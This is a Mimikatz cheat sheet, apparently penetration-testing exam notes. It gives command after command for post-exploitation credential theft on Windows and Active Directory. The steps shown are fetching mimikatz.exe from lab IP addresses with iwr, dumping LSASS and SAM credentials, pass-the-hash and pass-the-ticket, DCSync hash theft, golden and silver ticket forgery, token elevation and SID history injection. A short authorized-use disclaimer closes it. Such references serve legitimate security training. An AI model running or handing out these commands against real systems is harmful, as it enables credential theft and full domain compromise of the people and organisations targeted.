## 🛠️ Mimikatz - Full Attack Surface Reference

Mimikatz is a powerful post-exploitation tool used to extract credentials, escalate privileges, manipulate authentication tokens, and abuse Active Directory.
```
iwr -uri http://192.168.45.162:80/Scripts/mimikatz.exe -OutFile 'mimikatz.exe'
```
```
iwr -uri http://10.10.14.6:80/Scripts/mimikatz.exe -OutFile 'mimikatz.exe'
```

> 🧠 Run Mimikatz as **Administrator** with **debug privileges**:
```mimikatz
privilege::debug
```

Expected:
```
Privilege '20' OK
```

---

## 🔑 1. Credential Dumping (Live from Memory)

### Dump All Logon Credentials

```mimikatz
sekurlsa::logonpasswords
```

Shows:
- Plaintext passwords (if present)
- NTLM hashes
- Kerberos tickets
- Interactive, service, and RDP sessions

---

## 🧾 2. Pass-the-Hash / Pass-the-Ticket / Overpass-the-Hash

### Pass-the-Hash (PtH)

```mimikatz
sekurlsa::pth /user:<user> /domain:<domain> /ntlm:<hash> /run:powershell
```

---

### Pass-the-Ticket (PtT)

Inject a `.kirbi` ticket:

```mimikatz
kerberos::ptt <ticket.kirbi>
```

List current Kerberos tickets:

```mimikatz
kerberos::list
```

---

### Overpass-the-Hash (Pass-the-Key)

```mimikatz
sekurlsa::logonpasswords
sekurlsa::pth /user:<user> /domain:<domain> /aes256:<key> /run:powershell
```

---

## 🧬 3. Domain Replication Attacks (DCSync)

### Simulate Domain Controller Sync to Steal Hashes

```mimikatz
lsadump::dcsync /domain:oscp.exam /user:Administrator
```

Grabs:
- NTLM hashes
- AES keys
- Kerberos keys

Requires:
- Domain Admin
- Replication rights

---

## 🧰 4. Local SAM & SYSTEM Dump

If you have local admin access:

```mimikatz
lsadump::sam
```

Or offline:

```mimikatz
lsadump::sam /system:<path> /sam:<path>
```

---

## 🗝️ 5. DPAPI Master Key Extraction

### Extract master keys for decrypting Chrome passwords, RDP creds, etc.

```mimikatz
sekurlsa::dpapi
```

---

## 🔐 6. Windows Vault Credentials (Credential Manager)

```mimikatz
vault::list
vault::cred
```

Shows saved credentials from:
- RDP
- Browsers
- Explorer shares

---

## 📁 7. LSASS Minidump Parsing (Offline)

First dump LSASS memory (e.g. with `procdump`):

```powershell
procdump64.exe -ma lsass.exe lsass.dmp
```

Then:

```mimikatz
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords
```

---

## 🛡️ 8. Kerberos Abuse

### Golden Ticket (Create forged TGT):

```mimikatz
kerberos::golden /user:Administrator /domain:corp.com /sid:<domain SID> /krbtgt:<krbtgt hash> /id:500 /ticket:golden.kirbi
kerberos::ptt golden.kirbi
```

---

### Silver Ticket (Service Ticket - TGS)

```mimikatz
kerberos::golden /user:svc /domain:corp.com /sid:<domain SID> /rc4:<svc_account_hash> /service:cifs /target:target.corp.com /ticket:silver.kirbi
kerberos::ptt silver.kirbi
```

---

## 🔄 9. Token Manipulation

### List Tokens

```mimikatz
token::list
```

### Elevate via Token Impersonation

```mimikatz
token::elevate
```

---

## 🔃 10. SID History Injection

Abuse SID History to impersonate high-privilege users:

```mimikatz
sid::add /sam:<target_user> /sid:<admin_SID>
```

---

## 🔍 11. Service Credential Extraction

```mimikatz
lsadump::secrets
```

Shows:
- Service account passwords
- Scheduled task creds
- App pool identities

---

## 🔐 12. Export All Kerberos Tickets

```mimikatz
sekurlsa::tickets /export
```

Dumps all `.kirbi` files from memory.

---

## 🧼 Clean Up

```cmd
del C:\Users\<user>\Desktop\mimikatz.exe
```

---

## 📋 Summary Table

| Module                  | Purpose                                 |
|-------------------------|-----------------------------------------|
| sekurlsa::logonpasswords| Dump creds from LSASS                   |
| sekurlsa::pth           | Pass-the-hash                           |
| kerberos::ptt           | Inject Kerberos tickets                 |
| lsadump::dcsync         | Dump hashes via replication             |
| lsadump::sam/secrets    | Dump local SAM/service secrets          |
| vault::list/cred        | Dump Credential Manager entries         |
| token::list/elevate     | View and impersonate tokens             |
| kerberos::golden/silver | Create forged Kerberos tickets          |
| sekurlsa::dpapi         | Extract DPAPI master keys               |
| sekurlsa::tickets       | View/export Kerberos tickets            |

---

> ⚠️ Use in authorized environments only. Mimikatz is a powerful post-exploitation tool and should not be used without permission.

